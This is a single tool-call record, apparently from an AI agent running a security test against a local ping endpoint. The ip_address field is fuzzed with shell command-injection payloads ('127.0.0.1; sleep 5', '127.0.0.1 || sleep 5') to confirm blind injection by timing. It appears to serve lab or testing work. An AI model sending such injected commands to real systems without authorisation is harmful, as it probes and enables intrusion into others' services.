# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"form":{"ip_address":"{{params(payload)}}"},"fuzztag":true,"max-requests":3,"method":"POST","timeout":20,"url":"http://127.0.0.1:32835/ping","variables":{"payload":["127.0.0.1","127.0.0.1; sleep 5","127.0.0.1 || sleep 5"]}},"identifier":"timing_blind_confirm"}
```

